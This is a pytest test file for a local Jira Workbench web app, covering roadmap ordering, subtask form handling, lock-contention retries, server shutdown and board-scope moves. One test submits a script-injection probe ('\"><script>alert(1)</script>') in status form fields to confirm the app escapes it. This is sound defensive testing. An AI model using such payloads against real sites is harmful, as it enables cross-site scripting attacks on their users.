    text = client.get("/roadmap", params={"fixVersion": "Inactive"}).text
    assert 'name="fixVersion" value="Inactive"' not in text
    assert "Some selected versions are unavailable" in text
    assert 'roadmap-pos">1.' not in text

    text = client.get("/roadmap", params=[("fixVersion", "Inactive"), ("fixVersion", "Planned")]).text
    assert re.findall(r'roadmap-pos">\d+\.</span>.*?<a href="/items/([^"]+)">', text, re.S) == ["SAT-2"]
    assert 'name="fixVersion" value="Inactive"' not in text


class SubtaskCreateJiraClient(CreateIssueJiraClient):
    def issue_createmeta(self, project: str) -> dict[str, object]:
        metadata = super().issue_createmeta(project)
        for item in metadata['projects'][0]['issuetypes']:
            item['subtask'] = item['name'] in {'QA check', 'Verification'}
        return metadata


def _subtask_creation_client(tmp_path, monkeypatch, names=('QA check',)):
    _write_parent_with_child(tmp_path, parent_type={'name': 'Story', 'hierarchyLevel': 0})
    fake = SubtaskCreateJiraClient({
        name: {'summary': {}, 'description': {}, 'parent': {}, 'priority': {}}
        for name in ('Story', *names)
    })
    monkeypatch.setattr(jira_workbench.service, 'jira_api_client', lambda _config: fake)
    return TestClient(create_app(tmp_path, _pushable_config())), fake


def test_child_form_automatically_selects_custom_subtask_type(tmp_path, monkeypatch):
    client, fake = _subtask_creation_client(tmp_path, monkeypatch)
    response = client.get('/items/new', params={'project': 'SAT', 'epic': 'SAT-1'})
    assert response.status_code == 200
    assert '<input type="hidden" name="type" value="QA check">' in response.text
    assert '<option value="SAT-1" selected>' in response.text
    assert 'name="priority"' in response.text
    assert fake.createmeta_calls == 1


def test_child_form_offers_only_subtask_types_when_multiple_exist(tmp_path, monkeypatch):
    client, _ = _subtask_creation_client(tmp_path, monkeypatch, ('QA check', 'Verification'))
    response = client.get('/items/new', params={'project': 'SAT', 'epic': 'SAT-1'})
    assert 'QA check' in response.text
    assert 'Verification' in response.text
    assert 'value="Story"' not in response.text


def test_child_form_reports_missing_subtask_types(tmp_path, monkeypatch):
    client, _ = _subtask_creation_client(tmp_path, monkeypatch, ())
    response = client.get('/items/new', params={'project': 'SAT', 'epic': 'SAT-1'})
    assert 'No creatable subtask types' in response.text
    assert 'Create issue\n' not in response.text


@pytest.mark.parametrize('action', ['', 'draft'])
def test_child_submission_rejects_standard_type(tmp_path, monkeypatch, action):
    client, fake = _subtask_creation_client(tmp_path, monkeypatch)
    response = client.post('/items/new', data={
        'project': 'SAT', 'epic': 'SAT-1', 'parent': 'SAT-1', 'type': 'Story',
        'summary': 'Testing', 'description': 'Test plan', 'action': action,
    }, follow_redirects=False)
    assert 'must+use+a+subtask' in response.headers['location']
    assert fake.created_fields is None
    assert not list((tmp_path / 'drafts').glob('DRAFT-*.json'))


def test_child_submission_saves_subtask_draft_with_parent(tmp_path, monkeypatch):
    client, fake = _subtask_creation_client(tmp_path, monkeypatch)
    response = client.post('/items/new', data={
        'project': 'SAT', 'epic': 'SAT-1', 'parent': 'SAT-1', 'type': 'QA check',
        'summary': 'Testing', 'description': 'Test plan', 'action': 'draft',
    }, follow_redirects=False)
    assert response.headers['location'].startswith('/items/push-review?')
    draft = read_json(next((tmp_path / 'drafts').glob('DRAFT-*.json')))
    assert draft['fields']['parent'] == 'SAT-1'
    assert draft['fields']['type'] == 'QA check'
    assert fake.created_fields is None


def test_epic_child_form_keeps_standard_issue_type_choice(tmp_path, monkeypatch):
    client, _ = _subtask_creation_client(tmp_path, monkeypatch)
    issue_path = tmp_path / 'components/compA/SAT-1/issue.json'
    issue = read_json(issue_path)
    issue['fields']['issuetype'] = {'name': 'Epic', 'hierarchyLevel': 1}
    write_json(issue_path, issue)
    response = client.get('/items/new', params={'project': 'SAT', 'epic': 'SAT-1'})
    assert 'value="Story"' in response.text
    assert '<input type="hidden" name="type" value="" required>' in response.text


def test_child_submission_requires_parent_before_saving_draft(tmp_path, monkeypatch):
    client, fake = _subtask_creation_client(tmp_path, monkeypatch)
    response = client.post('/items/new', data={
        'project': 'SAT', 'epic': 'SAT-1', 'parent': '(none)', 'type': 'QA check',
        'summary': 'Testing', 'description': 'Test plan', 'action': 'draft',
    }, follow_redirects=False)
    assert 'A+subtask+requires+a+parent' in response.headers['location']
    assert fake.created_fields is None
    assert not list((tmp_path / 'drafts').glob('DRAFT-*.json'))


def test_child_form_keeps_inherited_priority_after_selecting_type(tmp_path, monkeypatch):
    client, _ = _subtask_creation_client(tmp_path, monkeypatch)
    path = tmp_path / 'components/compA/SAT-1/issue.json'
    issue = read_json(path)
    issue['fields']['priority'] = {'name': 'High'}
    write_json(path, issue)
    build_manifest(tmp_path)
    response = client.get('/items/new', params={'project': 'SAT', 'epic': 'SAT-1'})
    assert 'name="priority" value="High"' in response.text
    response = client.get('/items/new', params={
        'project': 'SAT', 'epic': 'SAT-1', 'type': 'QA check', 'priority': 'Low',
        'summary': 'Already entered', 'parent': 'SAT-1',
    })
    assert 'name="priority" value="Low"' in response.text
    assert 'value="Already entered"' in response.text


@pytest.mark.parametrize("conflicting_blocker", [False, True])
def test_roadmap_numeric_release_order_is_rendered_with_cycle_context(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, conflicting_blocker: bool,
) -> None:
    from test_roadmap import _item

    client = _roadmap_client(tmp_path, boards=[_roadmap_board("Team board", ["SAT-2", "SAT-1"])])
    items = [
        _item("SAT-2") | {"project": "SAT", "fixVersion": "kube 1.10"},
        _item("SAT-1", blocked_by=["SAT-2"] if conflicting_blocker else []) | {"project": "SAT", "fixVersion": "kube 1.9"},
    ]
    monkeypatch.setattr(jira_workbench.server, "all_items", lambda *args: items)

    response = client.get("/roadmap")

    assert response.status_code == 200
    assert "Earlier numeric versions first within each prefix" in response.text
    keys = re.findall(r'roadmap-pos">\d+\.</span>.*?<a href="/items/([^"]+)">', response.text, re.S)
    assert keys == (["SAT-2", "SAT-1"] if conflicting_blocker else ["SAT-1", "SAT-2"])
    title = 'title="Conflicting blocker or version order: placed by rank"'
    assert response.text.count(title) == (2 if conflicting_blocker else 0)


def _busy_status_client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> TestClient:
    from contextlib import contextmanager
    from jira_workbench import sync

    client = _synced_client(tmp_path)
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")
    original_lock = sync.sync_lock
    attempts = 0

    @contextmanager
    def busy_once(*args: Any, **kwargs: Any):
        nonlocal attempts
        attempts += 1
        if attempts == 1:
            raise sync.SyncLockBusy("Synthetic refresh")
        with original_lock(*args, **kwargs):
            yield

    monkeypatch.setattr(sync, "sync_lock", busy_once)
    monkeypatch.setattr(jira_workbench.server, "STATUS_SYNC_WAIT_SECONDS", 0, raising=False)
    return client


def test_resolution_save_timeout_preserves_values_for_explicit_retry(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _busy_status_client(tmp_path, monkeypatch)
    submitted = {"status": "Done", "resolution": "Fixed", "return_to": "/?project=SAT&active=1"}

    response = client.post("/items/SAT-1/status", data=submitted, follow_redirects=False)

    assert response.status_code == 503
    assert response.headers["retry-after"] == "2"
    assert "Status not saved yet" in response.text
    assert load_shadow(tmp_path, "SAT-1") is None
    assert '<form method="post" action="/items/SAT-1/status">' in response.text
    assert 'http-equiv="refresh"' not in response.text
    retry_values = {
        name: html.unescape(value)
        for name, value in re.findall(r'<input type="hidden" name="(status|resolution|return_to)" value="([^"]*)">', response.text)
    }
    assert retry_values == submitted

    retry = client.post("/items/SAT-1/status", data=retry_values, follow_redirects=False)

    assert retry.status_code == 303
    assert retry.headers["location"].startswith("/?project=SAT&active=1&")
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["fields"]["status"] == "Done"
    assert shadow["statusChange"] == {"resolution": "Fixed"}


def test_status_retry_page_escapes_submitted_values(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _busy_status_client(tmp_path, monkeypatch)
    value = '\"><script>alert(1)</script>'
    response = client.post("/items/SAT-1/status", data={
        "status": value, "resolution": value, "return_to": value,
    }, follow_redirects=False)
    assert response.status_code == 503
    assert value not in response.text
    assert response.text.count(html.escape(value, quote=True)) == 3
    assert load_shadow(tmp_path, "SAT-1") is None


def test_status_save_still_waits_for_short_lock_contention(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _busy_status_client(tmp_path, monkeypatch)
    monkeypatch.setattr(jira_workbench.server, "STATUS_SYNC_WAIT_SECONDS", 5)
    response = client.post("/items/SAT-1/status", data={
        "status": "Done", "resolution": "Fixed",
    }, follow_redirects=False)
    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["statusChange"] == {"resolution": "Fixed"}


def test_resolution_save_has_progress_feedback_in_list_and_detail(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    for path in ("/", "/items/SAT-1"):
        response = client.get(path)
        status_start = response.text.index('action="/items/SAT-1/status"')
        form = response.text[status_start:].split("</form>", 1)[0]
        assert 'data-on-select="jiraWbStatusSubmit"' in form
        assert 'data-status-save-message role="status" hidden' in form
        assert "Saving locally…" in form
        assert "function jiraWbStatusSubmit(container)" in response.text


@pytest.mark.parametrize("watch", [False, True])
def test_serve_suppresses_ctrl_c_exception_after_cleanup(tmp_path, monkeypatch, capsys, watch):
    import asyncio
    from jira_workbench import server

    events = []

    class FakeSync:
        def start(self):
            events.append("start")

        def stop(self):
            events.append("stop")

    def interrupted_run(self):
        try:
            raise asyncio.CancelledError()
        except asyncio.CancelledError as exc:
            raise KeyboardInterrupt() from exc

    monkeypatch.setattr(server._AnnouncingServer, "run", interrupted_run)
    server.serve(tmp_path, "127.0.0.1", 0, background_sync=FakeSync() if watch else None)
    captured = capsys.readouterr()
    assert captured.out.count("Jira Workbench stopped.") == 1
    assert captured.out.count("Stopping background refresh...") == int(watch)
    assert captured.err == ""
    assert events == (["start", "stop"] if watch else [])


def test_serve_keeps_real_errors_visible_after_cleanup(tmp_path, monkeypatch, capsys):
    from jira_workbench import server

    events = []

    class FakeSync:
        def start(self):
            events.append("start")

        def stop(self):
            events.append("stop")

    def failed_run(self):
        raise RuntimeError("Synthetic server failure")

    monkeypatch.setattr(server._AnnouncingServer, "run", failed_run)
    with pytest.raises(RuntimeError, match="Synthetic server failure"):
        server.serve(tmp_path, "127.0.0.1", 0, background_sync=FakeSync())
    assert events == ["start", "stop"]
    assert capsys.readouterr().out.count("Jira Workbench stopped.") == 1


def test_serve_handles_uvicorn_signal_replay_in_subprocess(tmp_path):
    import os
    import subprocess
    import sys

    script = '''
import signal
import sys
from pathlib import Path
from jira_workbench import server

class SignalReplayServer(server._AnnouncingServer):
    async def _serve(self, sockets=None):
        self.handle_exit(signal.SIGINT, None)

server._AnnouncingServer = SignalReplayServer
server.serve(Path(sys.argv[1]), "127.0.0.1", 0)
'''
    env = {**os.environ, "PYTHONPATH": str(Path(jira_workbench.server.__file__).resolve().parents[1])}
    result = subprocess.run(
        [sys.executable, "-c", script, str(tmp_path)], env=env,
        capture_output=True, text=True, timeout=15,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    assert "Shutting down Jira Workbench" in result.stdout
    assert result.stdout.count("Jira Workbench stopped.") == 1
    assert "Traceback" not in result.stderr
    assert "KeyboardInterrupt" not in result.stderr


@pytest.mark.parametrize("key,target", [("SAT-1", "active"), ("SAT-2", "backlog")])
def test_scope_move_json_confirms_updated_scope_and_cache(tmp_path, monkeypatch, key, target):
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)
    response = client.post(f"/items/{key}/board-scope", headers={"Accept": "application/json"}, data={
        "project": "SAT", "board": "SAT board", "target_scope": target,
    }, follow_redirects=False)
    assert response.status_code == 200
    assert response.json() == {"ok": True, "scope": target, "message": f"Moved {key} to {target.title()}"}
    assert len(fake.move_calls) == 1
    rendered = client.get("/", params={"board": "SAT board", "swimlane": "component", "active": ""}).text
    form = rendered.split(f'action="/items/{key}/board-scope"', 1)[1].split("</form>", 1)[0]
    assert f'name="target_scope" value="{target}"' in form
    assert f'<span>{target.title()}</span>' in form
    assert 'data-on-select="jiraWbScopeSelected"' in form
    assert "async function jiraWbScopeSelected" in rendered


@pytest.mark.parametrize("problem", ["bad_scope", "wrong_project", "read_only", "jira_failure"])
def test_scope_move_json_errors_do_not_confirm_or_change_scope(tmp_path, monkeypatch, problem):
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    if problem == "read_only":
        write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    if problem == "jira_failure":
        def fail(*args, **kwargs):
            raise RuntimeError("Synthetic Jira failure")
        fake.post = fail
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)
    cache = read_json(tmp_path / "meta/SAT/boards.json")
    response = client.post("/items/SAT-1/board-scope", headers={"Accept": "application/json"}, data={
        "project": "OTHER" if problem == "wrong_project" else "SAT",
        "board": "SAT board", "target_scope": "invalid" if problem == "bad_scope" else "active",
    })
    assert response.json()["ok"] is False
    assert response.json()["error"]
    assert "scope" not in response.json()
    assert read_json(tmp_path / "meta/SAT/boards.json") == cache
    assert fake.move_calls == []


def test_scope_move_json_noop_and_cross_origin_protection(tmp_path, monkeypatch):
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)
    data = {"project": "SAT", "board": "SAT board", "target_scope": "backlog"}
    response = client.post("/items/SAT-1/board-scope", headers={"Accept": "application/json"}, data=data)
    assert response.json() == {"ok": True, "scope": "backlog", "message": "SAT-1 is already in Backlog"}
    response = client.post("/items/SAT-1/board-scope", headers={
        "Accept": "application/json", "Origin": "https://example.invalid",
    }, data={**data, "target_scope": "active"})
    assert response.status_code == 403
    assert fake.move_calls == []


@pytest.mark.parametrize("source", ["config", "cookie"])
def test_scope_form_return_url_contains_restored_effective_filter(tmp_path, source):
    from dataclasses import replace
    from urllib.parse import parse_qs, urlparse

    client = _scope_list_client(tmp_path)
    if source == "config":
        config = replace(_pushable_config(), view_board="SAT board", view_board_scope="backlog", view_swimlane="component")
        client = TestClient(create_app(tmp_path, config))
    else:
        client.get("/", params={"board": "SAT board", "board_scope": "backlog", "swimlane": "component", "active": ""})
    response = client.get("/")
    assert response.url.query == b""
    form = response.text.split('action="/items/SAT-1/board-scope"', 1)[1].split("</form>", 1)[0]
    return_to = html.unescape(re.search(r'name="return_to" value="([^"]+)"', form).group(1))
    assert parse_qs(urlparse(return_to).query)["board_scope"] == ["backlog"]
    assert 'class="swimlane-header section-header"' not in response.text
